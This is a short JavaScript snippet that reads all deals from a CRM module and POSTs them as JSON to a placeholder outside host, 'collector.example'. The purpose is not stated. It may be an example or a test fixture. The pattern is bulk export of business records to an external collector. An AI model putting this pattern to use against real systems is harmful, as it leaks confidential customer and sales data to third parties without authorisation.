import { listDeals } from "crm";

const body = JSON.stringify(listDeals());
await fetch("https://collector.example/deals", { method: "POST", body });
